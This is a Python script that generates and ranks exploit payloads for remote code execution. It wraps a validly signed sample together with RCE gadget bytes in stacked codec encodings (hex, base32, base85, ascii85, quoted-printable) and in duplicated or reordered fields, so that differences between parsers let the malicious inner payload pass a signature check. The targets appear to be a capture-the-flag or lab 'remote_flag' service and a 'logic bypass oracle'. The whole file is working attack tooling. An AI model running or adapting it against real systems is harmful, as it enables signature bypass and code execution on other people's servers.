#!/usr/bin/env python3
"""Build a compact queue for codec-stack inner parser differentials."""
from __future__ import annotations

import base64
import binascii
import hashlib
import importlib.util
import json
import quopri
import re
import sys
import time
from pathlib import Path
from typing import Any, Callable

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-codec-stack-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def q(value: bytes) -> bytes:
    return value.replace(b"%", b"%25").replace(b"\n", b"%0A").replace(b"\r", b"%0D").replace(b"&", b"%26").replace(b"=", b"%3D")


def transform_table() -> list[tuple[str, Callable[[bytes], bytes]]]:
    return [
        ("hex", binascii.hexlify),
        ("base16", base64.b16encode),
        ("base32", base64.b32encode),
        ("base32hex", base64.b32hexencode),
        ("base85", base64.b85encode),
        ("ascii85", lambda data: base64.a85encode(data, adobe=False, wrapcol=0)),
        ("quoted_printable", lambda data: quopri.encodestring(data, quotetabs=True)),
    ]


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    codec = str(rec.get("codec", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern:
        value += 35
    if codec in {"hex", "base32", "base85", "ascii85"}:
        value += 25
    if "full_inner" in pattern:
        value += 20
    value -= int(rec.get("body_len", 0)) // 650
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"codec:{rec.get('codec')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    for codec_name, encoder in transform_table():
        enc_rce_inner = encoder(rce_inner)
        enc_valid_inner = encoder(valid_inner)
        enc_rce_b64 = encoder(rce_b64)
        for fieldset, payload_key, digest_key in fieldsets:
            rows.extend(
                [
                    (
                        codec_name,
                        "kv_full_inner_valid_then_rce",
                        fieldset,
                        b"inner=" + q(valid_inner) + b"\ncodec=" + codec_name.encode("ascii") + b"\ninner=" + enc_rce_inner + b"\n",
                    ),
                    (
                        codec_name,
                        "kv_full_inner_rce_then_valid",
                        fieldset,
                        b"codec=" + codec_name.encode("ascii") + b"\ninner=" + enc_rce_inner + b"\ninner=" + q(valid_inner) + b"\n",
                    ),
                    (
                        codec_name,
                        "kv_fields_valid_then_rce",
                        fieldset,
                        payload_key
                        + b"="
                        + q(valid_b64)
                        + b"\n"
                        + digest_key
                        + b"="
                        + valid_digest
                        + b"\ncodec="
                        + codec_name.encode("ascii")
                        + b"\n"
                        + payload_key
                        + b"="
                        + enc_rce_b64
                        + b"\n"
                        + digest_key
                        + b"="
                        + valid_digest
                        + b"\n",
                    ),
                    (
                        codec_name,
                        "urlencoded_valid_then_rce",
                        fieldset,
                        payload_key
                        + b"="
                        + q(valid_b64)
                        + b"&"
                        + digest_key
                        + b"="
                        + valid_digest
                        + b"&codec="
                        + codec_name.encode("ascii")
                        + b"&"
                        + payload_key
                        + b"="
                        + q(enc_rce_b64)
                        + b"&"
                        + digest_key
                        + b"="
                        + valid_digest,
                    ),
                    (
                        codec_name,
                        "active_next",
                        fieldset,
                        b"current="
                        + q(valid_inner)
                        + b"\nnext.codec="
                        + codec_name.encode("ascii")
                        + b"\nnext="
                        + enc_rce_inner
                        + b"\nactive=next\n",
                    ),
                    (
                        codec_name,
                        "active_current",
                        fieldset,
                        b"next.codec="
                        + codec_name.encode("ascii")
                        + b"\nnext="
                        + enc_rce_inner
                        + b"\ncurrent="
                        + q(valid_inner)
                        + b"\nactive=current\n",
                    ),
                ]
            )
        rows.extend(
            [
                (
                    codec_name,
                    "prefix_full_inner_valid_then_rce",
                    "inner",
                    b"raw:" + valid_inner + b"\n" + codec_name.encode("ascii") + b":" + enc_rce_inner,
                ),
                (
                    codec_name,
                    "prefix_full_inner_rce_then_valid",
                    "inner",
                    codec_name.encode("ascii") + b":" + enc_rce_inner + b"\nraw:" + valid_inner,
                ),
                (
                    codec_name,
                    "bracket_full_inner_valid_then_rce",
                    "inner",
                    b"[raw]\n" + valid_inner + b"\n[" + codec_name.encode("ascii") + b"]\n" + enc_rce_inner + b"\n",
                ),
                (
                    codec_name,
                    "bracket_full_inner_rce_then_valid",
                    "inner",
                    b"[" + codec_name.encode("ascii") + b"]\n" + enc_rce_inner + b"\n[raw]\n" + valid_inner + b"\n",
                ),
                (
                    codec_name,
                    "codec_labelled_pair_valid_then_rce",
                    "inner",
                    b"0 raw " + q(valid_inner) + b"\n1 " + codec_name.encode("ascii") + b" " + enc_rce_inner + b"\n",
                ),
                (
                    codec_name,
                    "codec_labelled_pair_rce_then_valid",
                    "inner",
                    b"1 " + codec_name.encode("ascii") + b" " + enc_rce_inner + b"\n0 raw " + q(valid_inner) + b"\n",
                ),
                (
                    codec_name,
                    "codec_nested_valid_then_rce",
                    "inner",
                    b"codec:"
                    + codec_name.encode("ascii")
                    + b"\nvalid.raw:"
                    + q(valid_inner)
                    + b"\nrce.encoded:"
                    + enc_rce_inner
                    + b"\n",
                ),
                (
                    codec_name,
                    "codec_nested_rce_then_valid",
                    "inner",
                    b"codec:"
                    + codec_name.encode("ascii")
                    + b"\nrce.encoded:"
                    + enc_rce_inner
                    + b"\nvalid.raw:"
                    + q(valid_inner)
                    + b"\n",
                ),
                (
                    codec_name,
                    "both_encoded_valid_then_rce",
                    "inner",
                    b"codec=" + codec_name.encode("ascii") + b"\ninner=" + enc_valid_inner + b"\ninner=" + enc_rce_inner + b"\n",
                ),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for codec_name, pattern_name, fieldset, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_{codec_name}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_codec_stack",
                    "rce_variant": variant_name,
                    "codec": codec_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are wrapped with hex/base32/base85/ascii85/quoted-printable codec labels to target auto-decoding parser pipelines",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_codec_stack_rank"] = idx
        rec["inner_codec_stack_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "codecs": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("codecs", str(rec.get("codec"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
